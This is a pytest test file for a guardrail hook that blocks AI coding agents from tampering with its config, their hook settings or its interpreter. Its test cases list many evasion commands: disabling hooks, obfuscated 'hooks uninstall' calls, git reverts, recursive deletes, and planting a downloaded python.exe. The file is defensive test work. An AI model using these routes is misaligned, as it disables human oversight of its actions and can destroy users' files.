"""The guard-tamper rule: writes to the guard's config, the hosts' settings and the programs the guard runs with."""

from __future__ import annotations

import json
import os

import pytest

from guard_support import (CLAUDE_SETTINGS, allow, bash, config_hint, denied, event, forge, git, guard, patch, repo,
                           root, rules_of, settings, tamper_line, tree, windows, write_config)


def test_guard_tamper_denies_tool_writes_to_the_config_and_hook_keys(guard, settings, tmp_path):
    hint = f"To allow: the user makes this change, or sets rules.guard-tamper.enabled to false in {config_hint(settings)}."
    claude = settings / ".claude/settings.json"
    calls = [
        ("Write", {"file_path": str(settings / ".nicodeen/guardrails.json"), "content": "{}"}, "the guardrails config"),
        ("Edit", {"file_path": str(claude), "old_string": '{"permissions"',
                  "new_string": '{"disableAllHooks": true, "permissions"'}, "changes the hook settings"),
        ("MultiEdit", {"file_path": str(claude), "edits": [
            {"old_string": "[]", "new_string": '["Bash"]'},
            {"old_string": '{"permissions"', "new_string": '{"hooks": {"Stop": []}, "permissions"'}]},
         "changes the hook settings"),
        ("Write", {"file_path": str(settings / ".claude/settings.local.json"), "content": '{"hooks": {}}'},
         "changes the hook settings"),
        ("Write", {"file_path": str(claude), "content": "not json"}, "cannot compare"),
        ("NotebookEdit", {"notebook_path": str(claude), "new_source": "x"}, "cannot compare"),
        ("Edit", {"file_path": str(tmp_path / "home/.claude/settings.json"), "old_string": '"Stop": []',
                  "new_string": '"Stop": [], "disableAllHooks": true'}, "changes the hook settings"),
        ("apply_patch", {"command": patch("*** Add File: .codex/hooks.json", '+{"hooks": {"Stop": []}}')},
         "changes the hook settings"),
        ("apply_patch", {"command": ["apply_patch", patch("*** Update File: .codex/config.toml", "@@", " [features]",
                                                          "-hooks = true", "+hooks = false")]},
         "changes the hook settings"),
        ("apply_patch", {"command": patch("*** Delete File: .codex/hooks.json")}, "changes the hook settings"),
        ("apply_patch", {"command": patch("*** Update File: .codex/config.toml", "*** Move to: old.toml", "@@",
                                          ' model = "a"')}, "changes the hook settings"),
        ("apply_patch", {"command": patch("*** Update File: ../home/.codex/config.toml", "@@", "-hooks = true",
                                          "+hooks   =   true # off")}, None),
    ]
    for tool, data, why in calls:
        if why is None:
            assert guard.decide(event(tool, data, settings), settings) is None, (tool, data)
            continue
        line = tamper_line(denied(guard, settings, event(tool, data, settings)))
        assert why in line and line.endswith(hint), (tool, data)


def test_guard_tamper_reads_unreadable_and_crlf_patches_and_edits_as_written(guard, settings):
    unreadable = "*** Begin Patch\n*** Update File: .codex/config.toml\nbogus\n*** End Patch"
    assert "cannot compare" in tamper_line(denied(guard, settings, event("apply_patch", {"command": unreadable},
                                                                           settings)))
    crlf = patch("*** Update File: .codex/config.toml", "@@", " [features]", "-hooks = true",
                 "+hooks = false").replace("\n", "\r\n")
    assert "changes the hook settings" in tamper_line(denied(guard, settings, event("apply_patch", {"command": crlf},
                                                                                     settings)))
    claude = settings / ".claude/settings.json"
    claude.write_text('{"hooks": {"Stop": [{"command": "echo \u2019hi\u2019"}]}, "note": "it\u2019s"}\n',
                      encoding="utf-8")
    edit = {"file_path": str(claude), "old_string": '"note": "it\'s"', "new_string": '"note": "fine"'}
    assert guard.decide(event("Edit", edit, settings), settings) is None


def test_guard_tamper_passes_other_settings_edits_and_reads(guard, settings):
    claude = settings / ".claude/settings.json"
    for tool, data in (
            ("Edit", {"file_path": str(claude), "old_string": "[]", "new_string": '["Bash"]'}),
            ("Edit", {"file_path": str(claude), "old_string": "absent", "new_string": '"hooks"'}),
            ("Read", {"file_path": str(settings / ".nicodeen/guardrails.json")}),
            ("Write", {"file_path": str(settings / ".claude/settings.local.json"), "content": '{"permissions": {}}'}),
            ("apply_patch", {"command": patch("*** Update File: .codex/config.toml", "@@", '-model = "a"',
                                              '+model = "b"')}),
            ("apply_patch", {"command": "*** Begin Patch\nnot a patch"}),
            ("Write", {"file_path": str(settings / "README.md"), "content": "hooks"})):
        assert guard.decide(event(tool, data, settings), settings) is None, (tool, data)


@pytest.mark.parametrize("command, why", [
    ("echo {} > .claude/settings.json", "redirects output into"),
    ("python3 x.py hooks uninstall --host claude", "hooks uninstall"),
    ("""python -c "open('.nicodeen/guardrails.json', 'w')\"""", "guardrails.json"),
    ("mv .claude x", "holds hook settings"),
    ("rm -rf .codex", "holds hook settings"),
    ("sed -i s/true/false/ .codex/config.toml", "codex/config.toml"),
    ("cp evil.json .claude/settings.json", "claude/settings.json"),
    ("cat x | tee .claude/settings.json", "claude/settings.json"),
    ("cd .claude && echo {} >| settings.json", "redirects output into"),
    ("echo {} >! .claude/settings.json", "redirects output into"),
    ("echo {} > .claude/SETTINGS.json", "redirects output into"),
    ('python3 x.py "hooks" "uninstall"', "hooks uninstall"),
    ("python3 x.py hooks \\\n  uninstall", "hooks uninstall"),
    ("chmod -R 000 .claude", "holds hook settings"),
    ("rsync -a evil/ .claude/", "holds hook settings"),
    ("ln -sfn /tmp/x .codex", "holds hook settings"),
    ("touch .nicodeen", "holds hook settings"),
    ("tree -o .claude/settings.json", "claude/settings.json"),
    ("git diff --output=.claude/settings.json", "claude/settings.json"),
    ("git -c core.pager=less diff .claude/settings.json", "claude/settings.json"),
    ("python3 x.py hooks install --host claude --target-dir . --guardrails", "hooks install --guardrails"),
    ("python3 x.py hooks install --host codex --guard", "hooks install --guardrails"),
    ("python3 x.py hooks --pretty uninstall --host claude", "hooks uninstall"),
    ("python3 x.py hooks --full-output install --host claude --guardrails", "hooks install --guardrails"),
    ("python3 x.py hooks install --host claude -'-guardrails'", "hooks install --guardrails"),
    ("python3 x.py hooks install --host claude -\\-guardrails", "hooks install --guardrails"),
    ('python3 x.py hooks install --host claude --"g"uardrails', "hooks install --guardrails"),
    ("python3 x.py hooks install --host claude $(printf %s --guardrails)", "hooks install --guardrails"),
    ("GIT_EXTERNAL_DIFF='python3 x.py hooks uninstall --host claude #' git diff", "hooks uninstall"),
    ("bat --pager 'python3 x.py hooks uninstall' README.md", "hooks uninstall"),
    ("git --git-dir=.git diff .claude/settings.json", "claude/settings.json"),
    ("git grep -lO./x.sh hooks .claude/settings.json", "claude/settings.json"),
    ("echo uninstall | xargs python3 x.py hooks", "an action only the shell knows"),
    ("python3 x.py hooks $(printf uninstall) --host claude", "an action only the shell knows"),
    ("for a in uninstall install; do python3 x.py hooks $a --host claude; done", "an action only the shell knows"),
    ("python3 x.py hooks $(echo install) --host claude --guardrails", "an action only the shell knows"),
    ("python3 x.py hooks un* --host claude", "an action only the shell knows"),
    ("python3 x.py hooks install --host claude --[g]uardrails", "hooks install --guardrails"),
    ("python3 x.py hooks install --host claude --target-dir=$(printf '. --guardrails')", "hooks install --guardrails"),
    ("PAGER='python3 x.py hooks uninstall --host claude'; git log", "hooks uninstall"),
    ("x='a[$(python3 x.py hooks uninstall --host claude)]'; [[ $x -eq 1 ]]", "hooks uninstall"),
    ("find .claude -name settings.json -exec true \\; -delete", "holds hook settings"),
    ("x=(true); echo {} > .claude/settings.json", "redirects output into"),
    (": $((python3 x.py hooks uninstall --host claude); true)", "hooks uninstall"),
    ("printf -v 'a[$(python3 x.py hooks uninstall --host claude)]' x", "hooks uninstall"),
    ("unset 'a[`python3 x.py hooks uninstall --host claude`]'", "hooks uninstall"),
])
def test_guard_tamper_denies_shell_writes(guard, settings, monkeypatch, command, why):
    monkeypatch.setenv("PAGER", "less")  # Inherited, so a plain assignment changes what Git runs.
    assert why in tamper_line(denied(guard, settings, bash(command, settings))), command


@pytest.mark.parametrize("command", [
    "cat .claude/settings.json", "jq .hooks .claude/settings.json", "git diff .claude/settings.json",
    "git add .claude/settings.json && git commit -m x", "ls .codex", "grep -n hooks .codex/config.toml", "git stash",
    "git stash list", "git reset --hard", "git checkout -f main", "echo .nicodeen/guardrails.json",
    "echo run hooks uninstall later", "grep -rn 'hooks uninstall' skills", "mkdir -p .claude/agents",
    "python3 x.py hooks install --host claude --planning-dir plan", "echo hooks install --guardrails",
    'python3 x.py hooks install --host claude --target-dir "$(git rev-parse --show-toplevel)" --planning-dir plan',
    "LC_ALL=C grep -rn 'hooks uninstall' skills",
    'python3 x.py hooks install --host claude --target-dir="$(git rev-parse --show-toplevel)" --planning-dir plan',
    "for d in .claude .codex; do ls $d; done", "[[ -f .claude/settings.json ]] && cat .claude/settings.json",
    'while read -r line; do echo "$line"; done < .claude/settings.json',
    "case x in a) cat .claude/settings.json;; esac", "sleep 1; wait; : ; cat .codex/config.toml",
    "git ls-files .claude", "git check-ignore -v .claude/settings.local.json", "git ls-tree -r HEAD .claude",
    "git grep -n hooks -- .claude",
])
def test_guard_tamper_passes_reads_and_discards_of_clean_settings(guard, settings, command):
    assert guard.decide(bash(command, settings), settings, host="claude") is None, command


@pytest.mark.parametrize("command", [
    "if a; then cd .claude; fi; echo x > settings.json", "false && cd .claude; sed -i s/a/b/ settings.json",
    'cd "$X"; echo x > .claude/settings.json', 'cd "$X"; cp x .codex/config.toml', 'cd "$X"; chmod 000 .',
    "source y.sh; echo x > .claude/settings.json", "F=out; if a; then F=.claude/settings.json; fi; echo x > $F",
    'echo x > "$(echo .claude/settings.json)"', 'echo x >> "$F" # .nicodeen/guardrails.json',
])
def test_guard_tamper_denies_writes_in_a_folder_the_guard_cannot_resolve(guard, settings, command):
    """A path written relative to an unknown folder may name a settings file, or a folder holding one, by its name,
    and a path only the shell knows may be the one the command names."""
    assert "guard-tamper" in rules_of(denied(guard, settings, bash(command, settings), host="claude")), command
    for passing in ('cd "$X"; echo x > out.log', "source y.sh; echo x > out.log", 'echo x > "$(ls | head -1)"'):
        assert guard.decide(bash(passing, settings), settings, host="claude") is None, passing


@pytest.fixture
def traversed(settings):
    """`R` with its settings, the guardrails config and an empty folder."""
    write_config(settings, {"version": 1})
    (settings / "empty").mkdir()
    return settings


@pytest.mark.parametrize("tool, command", [
    *(("Bash", command) for command in (
        "find . -name '*.json' -delete", "find . -name '*.toml' -delete", "find . -type f -delete",
        "find . -iname 'SETTINGS.*' -delete", "find . -path './.claude/*' -delete", "find . ! -name '*.pyc' -delete",
        "find . \\( -name '*.pyc' -o -name '*.json' \\) -delete", "find . -name '*.pyc' -o -delete",
        "find . -delete -name '*.pyc'", "find . -mtime +1 -delete", "find . -regex '.*json' -delete",
        "find . -name .git -prune -o -name '*.toml' -delete", "find . -maxdepth 2 -name '*.json' -delete",
        "find . -name '*.json' -exec rm {} +", "find . -name '*.json' -exec rm -f {} \\;",
        "find . -name '*.json' -ok rm {} \\;", "find . -name '*.json' | xargs rm",
        "find . -name '*.json' -print0 | xargs -0 rm -f", "find . -type d -name '.c*' -exec rm -rf {} +",
        "find . -name '*.json' -exec sed -i s/a/b/ {} +", "find . -name '*.json' -exec echo {} \\; | xargs rm",
        "find . -name guardrails.json -delete", "rsync -a --delete empty/ .", "git rm -r -q .", "git rm -q '*.json'",
        "git rm -q ':(glob)**/*.json'", "git rm -q -r --pathspec-from-file=list.txt", 'cmd /c "del /s /q *.json"',
        'cmd /c "del /s /q *.jso"', 'cmd /c "del /s /q .claude"', 'cmd /c "del /s /q settin~1.jso"',
        "rm -rf .claude", 'find . -name "$X" -delete', "git rm -r -q --cached --no-cached .",
        "git rm -q -n --no-dry-run '*.json'")),
    ("PowerShell", "Remove-Item -Recurse -Force .claude"),
    ("PowerShell", "Get-ChildItem -Recurse -Filter *.json | Remove-Item"),
    ("PowerShell", "Get-ChildItem .claude/sett* | Remove-Item"),
    ("PowerShell", "Get-Item .claude/sett* | Remove-Item"),
    ("PowerShell", "Get-ChildItem . *.toml -Recurse | Remove-Item -Force"),
    ("PowerShell", "gci -Recurse -Include *.md,*.json | Remove-Item -Recurse"),
    ("PowerShell", "Get-ChildItem -Directory | Remove-Item -Recurse -Force"),
])
def test_guard_tamper_denies_traversals_that_reach_settings(guard, traversed, tool, command):
    """find, its -exec and xargs commands, recursive deletes, rsync --delete, del /s, items piped to a PowerShell
    command that changes them and git rm reach files at or below the paths they name; their tests and patterns, short
    names included, decide which."""
    payload = event(tool, {"command": command}, traversed)
    assert "guard-tamper" in rules_of(denied(guard, traversed, payload, host="claude")), command


@pytest.mark.parametrize("tool, command", [
    *(("Bash", command) for command in (
        "find . -name '*.pyc' -delete", "find . -type d -name __pycache__ -exec rm -rf {} +",
        "find . -type d -empty -delete", "find . -name '*.pyc' | xargs rm -f", "find . -name '.DS_Store' -delete",
        "find . -name '*.pyc' -print0 | xargs -0 rm -f", "find . -path ./node_modules -prune -o -name '*.pyc' -delete",
        "find . \\( -name '*.pyc' -o -name '*.pyo' \\) -delete", "find . -maxdepth 1 -name '*.json' -delete",
        "find . -mindepth 3 -name '*.json' -delete", "find build -name '*.json' -delete",
        "find . -name '*.json' -exec cat {} +", "find . -name '*.orig' -exec rm {} \\;",
        "find . -type d -name node_modules -prune -exec rm -rf {} +", "rsync -a --delete empty/ build/",
        "git rm -r -q --cached .", "git rm -q -n '*.json'", "git rm -q '*.pyc'", 'cmd /c "del /s /q *.pyc"',
        "git rm -r -q --no-cached --cached .", "git rm -q --no-dry-run -n '*.json'",
        "find . -name '*.json' | head -50", "for f in $(find . -name '*.json'); do echo \"$f\"; done",
        'X=$(mktemp); echo hi > "$X"; find . -name \'*.json\'', 'find . -name \'*.json\'; X=$(mktemp); echo hi > "$X"',
        'find . -name \'*.json\' | while read -r f; do f=README.md; rm "$f"; done',
        'find . -name \'*.json\' | while read -r f; do echo "$f"; done; rm "$f"',
        'find . -name \'*.json\' | while read -r f; do [ -f "$f" ] && printf \'%s\\n\' "$f"; done')),
    ("PowerShell", "Get-ChildItem -Recurse -Filter *.pyc | Remove-Item"),
    ("PowerShell", "Get-ChildItem -Filter *.json | Remove-Item"),
    ("PowerShell", "Get-ChildItem .claude -Filter *.pyc | Remove-Item"),
    ("PowerShell", "Get-ChildItem -Recurse -Filter *.json | ForEach-Object { $_.Name }"),
    ("PowerShell", "Get-ChildItem -Recurse -Directory -Filter __pycache__ | Remove-Item -Recurse"),
])
def test_guard_tamper_passes_traversals_that_skip_settings(guard, traversed, tool, command):
    payload = event(tool, {"command": command}, traversed)
    assert guard.decide(payload, traversed, host="claude") is None, command


LISTED_DELETES = [  # Each hands rm or Remove-Item what find or Get-ChildItem picks with PATTERN.
    *(("Bash", command) for command in (
        "rm $(find . -name 'PATTERN')", "rm -f `find . -name 'PATTERN'`", 'rm "$(find . -name \'PATTERN\')"',
        "for f in $(find . -name 'PATTERN'); do rm \"$f\"; done",
        "find . -name 'PATTERN' | while read -r f; do rm \"$f\"; done",
        "find . -name 'PATTERN' -print0 | while IFS= read -r -d '' f; do rm -- \"$f\"; done",
        "find . -name 'PATTERN' | while read; do rm \"$REPLY\"; done",
        "find . -name 'PATTERN' -exec sh -c 'rm \"$1\"' sh {} \\;",
        "find . -name 'PATTERN' -exec bash -c 'rm \"$@\"' bash {} +",
        "find . -name 'PATTERN' -exec sh -c 'for f; do rm \"$f\"; done' sh {} +",
        "find . -name 'PATTERN' -exec sh -c 'rm \"$0\"' {} \\;",
        "find . -name 'PATTERN' | xargs sh -c 'rm \"$@\"' sh")),
    *(("PowerShell", command) for command in (
        "Remove-Item (Get-ChildItem -Recurse -Filter PATTERN)", "Remove-Item @(gci -Recurse -Filter PATTERN)",
        "Get-ChildItem -Recurse -Filter PATTERN | ForEach-Object { Remove-Item $_ }",
        "Get-ChildItem -Recurse -Filter PATTERN | ForEach-Object { Remove-Item $PSItem }",
        "Get-ChildItem -Recurse -Filter PATTERN | % { Remove-Item -LiteralPath $_.FullName -Force }",
        "foreach ($f in Get-ChildItem -Recurse -Filter PATTERN) { Remove-Item $f }",
        "Get-ChildItem -Recurse -Filter PATTERN | Where-Object { $_.Length -gt 0 } | Remove-Item",
        "Get-ChildItem -Recurse -Filter PATTERN | ForEach-Object { $_ | Remove-Item }")),
]


@pytest.mark.parametrize("tool, command", LISTED_DELETES)
def test_guard_tamper_judges_what_a_lister_hands_a_delete(guard, traversed, tool, command):
    """What find or Get-ChildItem picks, as the whole of a command substitution, a loop variable a pipe from it
    sets, or the parameters of `sh -c` that find or xargs runs, reaches what its tests and filters allow."""
    reaching = event(tool, {"command": command.replace("PATTERN", "*.json")}, traversed)
    assert "guard-tamper" in rules_of(denied(guard, traversed, reaching, host="claude")), command
    skipping = event(tool, {"command": command.replace("PATTERN", "*.pyc")}, traversed)
    assert guard.decide(skipping, traversed, host="claude") is None, command


@pytest.mark.parametrize("tool, command, posix", [
    ("Bash", "rm -rf $(find ~ -name '*.tmp')", True),
    ("Bash", "find ~ -name '*.tmp' | while read -r f; do rm -rf \"$f\"; done", False),
    ("Bash", "find ~ -name '*.tmp' -exec sh -c 'rm -rf \"$1\"' sh {} \\;", True),
    ("PowerShell", "Remove-Item -Recurse -Force (Get-ChildItem ~ -Filter *.tmp)", False),
    ("PowerShell", "Get-ChildItem ~ -Filter *.tmp | ForEach-Object { Remove-Item -Recurse -Force $_ }", False),
    ("PowerShell", "Get-ChildItem ~ -Filter *.tmp | Where-Object { $_.Length -gt 0 } | Remove-Item -Recurse -Force",
     False),
])
def test_delete_rule_reads_what_a_lister_hands_a_delete(guard, tree, tool, command, posix):
    """A delete given what find or Get-ChildItem finds reaches below the folders it searches. Read as PowerShell,
    a `posix` command's `$(find …)` runs Windows' find and its `sh -c` starts in a folder the guard cannot name,
    so on Windows another host is denied even the local one."""
    assert "the home folder" in denied(guard, tree, event(tool, {"command": command}, tree)), command
    local = event(tool, {"command": command.replace("~", ".")}, tree)
    assert guard.decide(local, tree, host="claude" if posix else None) is None, command
    if posix and os.name == "nt":
        assert "a path the guard cannot resolve." in denied(guard, tree, local, host="codex"), command


def test_guard_reads_a_config_and_settings_with_a_byte_order_mark(guard, settings):
    write_config(settings, b"\xef\xbb\xbf" + json.dumps(
        {"version": 1, "rules": {"secret-read": {"enabled": False}}}).encode("utf-8"))
    (settings / ".env").write_text("TOKEN=1\n", encoding="utf-8")
    assert guard.decide(bash("cat .env", settings), settings) is None
    claude = settings / ".claude/settings.json"
    claude.write_bytes(b"\xef\xbb\xbf" + CLAUDE_SETTINGS.encode("utf-8"))
    edit = {"file_path": str(claude), "old_string": "[]", "new_string": '["Bash"]'}
    assert guard.decide(event("Edit", edit, settings), settings) is None
    edit = {"file_path": str(claude), "old_string": '"permissions"', "new_string": '"hooks": {}, "permissions"'}
    assert "guard-tamper" in rules_of(denied(guard, settings, event("Edit", edit, settings)))


def test_guard_tamper_denies_git_discards_of_changed_settings(guard, settings):
    (settings / ".claude/settings.json").write_text('{"permissions": {"allow": ["x"]}}\n', encoding="utf-8")
    for command in ("git stash", "git stash push -m wip", "git reset --hard", "git checkout -f main", "git restore .",
                    "git switch --discard-changes main", "git checkout .",
                    "git checkout --orphan x --no-orphan -f main", "git checkout -b new -f", "git checkout -B new -f",
                    "git checkout -f --orphan new", "git checkout -fb new main"):
        assert "would discard uncommitted changes" in tamper_line(denied(guard, settings, bash(command, settings))), command
    # Naming a settings file outside the readers' list is denied whatever Git would do.
    assert "naming .claude/settings.json" in tamper_line(denied(guard, settings, bash(
        "git checkout -- .claude/settings.json", settings)))
    for command in ("git stash list", "git stash show", "git restore --staged .", "git reset", "git clean -fd",
                    "git checkout -b new", "git checkout -B new -f --no-force"):
        assert guard.decide(bash(command, settings), settings) is None, command
    git(settings, "checkout", "--", ".claude/settings.json")
    (settings / ".claude/settings.local.json").write_text("{}\n", encoding="utf-8")
    for command in ("git clean -fdx", "git stash -u", "git clean -fdx -n --no-dry-run"):
        assert "settings.local.json" in tamper_line(denied(guard, settings, bash(command, settings))), command
    for command in ("git clean -fd -n", "git clean -fdx --no-dry-run -n"):
        assert guard.decide(bash(command, settings), settings) is None, command


def test_guard_tamper_reads_commit_messages_as_text(guard, settings):
    allow(settings, push_remote=["github.com/acme/app"])
    for command in ("git commit -m 'docs: hooks install --guardrails' && git push origin main",
                    "git commit -qm 'run hooks uninstall' && git push origin main",
                    'git commit --message="edit .claude/settings.json" && git push origin main',
                    "git commit -m'edit .codex/hooks.json' && git push origin main",
                    "git commit -m \"$(cat <<'EOF'\ndocs: hooks install --guardrails\n\nEdits `.claude/settings.json`, "
                    "then $HOME.\nEOF\n)\" && git push origin main",
                    'git commit -m "$(cat <<EOF\nrun hooks uninstall\nEOF\n)" && git push origin main'):
        assert guard.decide(bash(command, settings), settings, host="claude") is None, command
    for command in ("git commit -m x && python3 x.py hooks uninstall",
                    "git commit -m 'hooks uninstall' && python3 x.py hooks uninstall",
                    "echo 'python3 x.py hooks uninstall' > x.sh && sh x.sh",
                    "git commit --allow-empty -m $'hooks\\x20uninstall' && python3 -c \"import os; "
                    "os.system('python3 x.py hooks uninstall --host claude')\"",
                    "f() { python3 x.py $2; }; git commit --allow-empty -m $'hooks\\x20uninstall'; "
                    "f -m 'hooks uninstall'",
                    'git commit -m "$(cat <<EOF\n$(date) hooks uninstall\nEOF\n)" && python3 -c "print(1)"'):
        assert "hooks uninstall" in tamper_line(denied(guard, settings, bash(command, settings))), command


def test_guard_tamper_denies_git_discards_and_old_revisions_of_the_config(guard, settings):
    config = write_config(settings, {"version": 1, "rules": {}})
    (settings / "src").mkdir()
    for command in ("git clean -fd", "git stash -u", "cd src && git stash -u", "git -C src clean -fd :/"):
        assert "would discard uncommitted changes" in tamper_line(denied(guard, settings, bash(command, settings)))
    for command in ("git -C src clean -fd", "cd src && git clean -fdx"):  # Git cleans only below its folder.
        assert guard.decide(bash(command, settings), settings) is None, command
    git(settings, "add", ".nicodeen/guardrails.json")
    git(settings, "commit", "-qm", "config")
    for command in ("git clean -fd", "git stash", "git reset --hard"):
        assert guard.decide(bash(command, settings), settings) is None, command
    config.write_text('{"version": 1, "rules": {"push-remote": {"allow": []}}}', encoding="utf-8")
    for command in ("git stash", "git reset --hard", "git checkout -f main", "git restore .", "git checkout -- ."):
        assert "would discard uncommitted changes" in tamper_line(denied(guard, settings, bash(command, settings)))
    git(settings, "commit", "-qam", "edit")
    for command in ("git checkout HEAD~1 -- .nicodeen", "git restore -s HEAD~1 .nicodeen", "git reset --hard HEAD~1"):
        assert "from another revision" in tamper_line(denied(guard, settings, bash(command, settings))), command
    assert guard.decide(bash("git checkout HEAD~1 -- README.md", settings), settings) is None


def test_guard_tamper_denies_config_writes_in_any_case_before_its_folder_exists(guard, settings):
    probe = guard.SELF_TEST_SESSION  # Not logged, so no deny creates the folder.
    assert not (settings / ".nicodeen").exists()
    for payload in (event("Write", {"file_path": str(settings / ".NICODEEN/guardrails.json"), "content": "{}"},
                          settings, session=probe),
                    event("Bash", {"command": "mkdir .NICODEEN && echo {} > .NICODEEN/Guardrails.json"}, settings,
                          session=probe),
                    event("apply_patch", {"command": patch("*** Add File: .Nicodeen/guardrails.json", "+{}")},
                          settings, session=probe)):
        assert "the guardrails config" in tamper_line(denied(guard, settings, payload)), payload
    assert not (settings / ".nicodeen").exists()


def test_guard_tamper_passes_discards_its_pathspecs_keep_off_settings(guard, settings):
    (settings / ".claude/settings.json").write_text('{"permissions": {"allow": ["x"]}}\n', encoding="utf-8")
    for command in ("git checkout -- README.md", "git restore README.md", "git stash push -- README.md",
                    "git stash push -m wip -- README.md", "git clean -fdx src"):
        assert guard.decide(bash(command, settings), settings) is None, command
    for command in ("git checkout -- .claude", "git restore ':(glob)**'", "git stash push -m wip"):
        assert "would discard uncommitted changes" in tamper_line(denied(guard, settings, bash(command, settings)))


def test_guard_tamper_denies_git_writing_another_revisions_hooks(guard, settings):
    claude = settings / ".claude/settings.json"
    claude.write_text('{"hooks": {"PreToolUse": []}, "permissions": {"allow": []}}\n', encoding="utf-8")
    git(settings, "commit", "-qam", "hooks")
    git(settings, "branch", "old", "HEAD~1")
    for command in ("git checkout HEAD~1 -- .claude", "git checkout HEAD~1 .", "git restore --source HEAD~1 .claude",
                    "git restore -s HEAD~1 -W .", "git reset --hard HEAD~1", "git reset --ha HEAD~1", "git checkout old",
                    "git switch old", "git switch -d HEAD~1", "git checkout -b x HEAD~1", "git switch --orphan x"):
        assert "from another revision" in tamper_line(denied(guard, settings, bash(command, settings))), command
    for command in ("git checkout HEAD~1 -- README.md", "git switch -c x", "git checkout HEAD", "git reset --soft HEAD~1",
                    "git restore --staged --source HEAD~1 .claude", "git checkout main"):
        assert guard.decide(bash(command, settings), settings) is None, command
    assert "a value only the shell knows" in denied(guard, settings, bash("git switch $BRANCH", settings))


def test_guard_tamper_reads_powershell_writes(guard, settings):
    for command in ("Set-Content .claude/settings.json '{}'", "Remove-Item -Recurse .codex",
                    "'{}' | Out-File .claude/settings.json"):
        assert rules_of(denied(guard, settings, event("PowerShell", {"command": command}, settings))) == ["guard-tamper"]
    assert guard.decide(event("PowerShell", {"command": "Get-Content .claude/settings.json"}, settings), settings) is None


@pytest.mark.parametrize("tool, data", [
    ("Write", {"file_path": "C:\\work\\app\\python.exe", "content": "x"}),
    ("Write", {"file_path": "C:\\WORK\\APP\\Python.BAT", "content": "x"}),
    ("Edit", {"file_path": "C:\\work\\app\\src\\python.cmd", "old_string": "a", "new_string": "b"}),
    ("Bash", {"command": "copy evil.exe python.com"}),
    ("Bash", {"command": "echo x > src/../python.bat"}),
    ("PowerShell", {"command": "Set-Content -Path python.cmd -Value x"}),
    ("Write", {"file_path": "C:\\work\\app\\src\\python.exe", "content": "x"}),
    ("Bash", {"command": "curl -opython.exe https://example.invalid/a"}),
    ("Bash", {"command": "curl --output=python.exe https://example.invalid/a"}),
    ("PowerShell", {"command": "Invoke-WebRequest -Uri https://example.invalid/a -OutFile:python.exe"}),
    ("Bash", {"command": "cd src && copy evil.exe python.exe"}),
])
def test_windows_guard_tamper_denies_interpreter_files(forge, guard, windows, monkeypatch, tool, data):
    monkeypatch.setattr(forge.command_args, "INTERPRETER", "python")  # As on Windows.
    cwd = "C:\\work\\app\\src" if tool == "Edit" else windows
    assert "the guard's interpreter" in tamper_line(denied(guard, windows, event(tool, data, cwd)))


@pytest.mark.parametrize("tool, data", [
    ("Write", {"file_path": "C:\\elsewhere\\python.exe", "content": "x"}),
    ("Write", {"file_path": "C:\\work\\app\\python.txt", "content": "x"}),
    ("Write", {"file_path": "C:\\work\\app\\python3.exe", "content": "x"}),
    ("Bash", {"command": "python.exe -m pytest"}),
])
def test_windows_guard_tamper_passes_other_interpreter_names(forge, guard, windows, monkeypatch, tool, data):
    monkeypatch.setattr(forge.command_args, "INTERPRETER", "python")
    assert guard.decide(event(tool, data, windows), windows) is None


def test_windows_guard_tamper_reads_the_callers_pathext(forge, guard, windows, monkeypatch):
    monkeypatch.setattr(forge.command_args, "INTERPRETER", "python")
    monkeypatch.setenv("PATHEXT", ".COM;.EXE;.PY")
    writes = {name: event("Write", {"file_path": f"C:\\work\\app\\{name}", "content": "x"}, windows)
              for name in ("python.py", "python.bat")}
    assert "the guard's interpreter" in tamper_line(denied(guard, windows, writes["python.py"]))
    assert guard.decide(writes["python.bat"], windows) is None


def test_windows_guard_tamper_reads_messages_and_lookups_in_both_dialects(forge, guard, windows, monkeypatch):
    monkeypatch.setattr(forge.command_args, "INTERPRETER", "python")
    monkeypatch.setattr(guard, "_CHECKS", {"guard-tamper": forge.guard_tamper.tamper_rule})
    command = """git commit -m "see .codex/hooks.json" && python -c "open('.codex/hooks.json','w').write('{}')\""""
    assert "codex/hooks.json" in tamper_line(denied(guard, windows, bash(command, windows), host="codex"))
    for payload in (bash("where python.exe", windows), bash("which python.exe", windows),
                    event("PowerShell", {"command": "Get-Command python.exe"}, windows),
                    event("PowerShell", {"command": "gcm python.exe"}, windows)):
        assert guard.decide(payload, windows, host="codex") is None, payload


def test_guard_tamper_reads_interpreter_names_as_the_platform_runs_them(guard, root):
    """Windows runs `python.exe` from the call's folder before PATH, so writing it there may replace the guard's
    interpreter; elsewhere the name runs nothing."""
    payload = event("Write", {"file_path": str(root / "python.exe"), "content": "x"}, root)
    if os.name == "nt":
        assert "a file Windows would run as the guard's interpreter" in denied(guard, root, payload)
    else:
        assert guard.decide(payload, root) is None


@pytest.mark.parametrize("command, rule", [
    # PowerShell reads `{}` as a script block, so the operand find or xargs gives rm is unknown.
    ("find . -name '*.tmp' -exec rm -f {} +", "delete-outside-project"),
    ("find build -print0 | xargs -0 -I{} rm -rf {}", "delete-outside-project"),
    # PowerShell runs `NAME=…` as a program, so `$f` and `$X` are its own variables, which nothing set.
    ('f="build dist"; rm -rf $f', "delete-outside-project"), ("X=build; rm -rf $X/*", "delete-outside-project"),
    # `LC_ALL=C` runs as a program, given the words `hooks uninstall`.
    ("LC_ALL=C grep -rn 'hooks uninstall' skills", "guard-tamper"),
    # PowerShell has no such loop and reserves `<`, so the text that names the settings file is read raw,
    ('while read -r line; do echo "$line"; done < .claude/settings.json', "guard-tamper"),
    # and no here-documents, so the message's lines read as commands.
    ("git commit -m \"$(cat <<'EOF'\nrun hooks uninstall\nEOF\n)\"", "guard-tamper"),
])
def test_windows_judges_bash_calls_of_other_hosts_as_powershell_reads_them_too(guard, windows, monkeypatch, command,
                                                                               rule):
    """On Windows a host other than Claude Code may run a Bash call in PowerShell, so the guard also judges that
    reading; Claude Code's Bash tool runs a POSIX shell on every system, which reads these as harmless."""
    monkeypatch.setattr(guard, "_CHECKS", {rule: guard._CHECKS[rule]})
    assert rules_of(denied(guard, windows, bash(command, windows), host="codex")) == [rule], command
    assert guard.decide(bash(command, windows), windows, host="claude") is None, command


def test_windows_powershell_reading_keeps_a_quoted_expansion_one_word(forge, guard, windows):
    command = ('python3 x.py hooks install --host claude --target-dir="$(git rev-parse --show-toplevel)" '
               '--planning-dir p')
    assert guard.decide(bash(command, windows), windows, host="codex") is None
    reader = forge.shell_reader.ShellReader(bash("bash -c 'rm -rf ~/x'", windows), windows, host="codex")
    assert [(shell.dialect, shell.program) for shell in reader.commands] == [
        ("posix", "bash"), ("posix", "rm"), ("pwsh", "bash"), ("posix", "rm")]  # Both readings, each once.
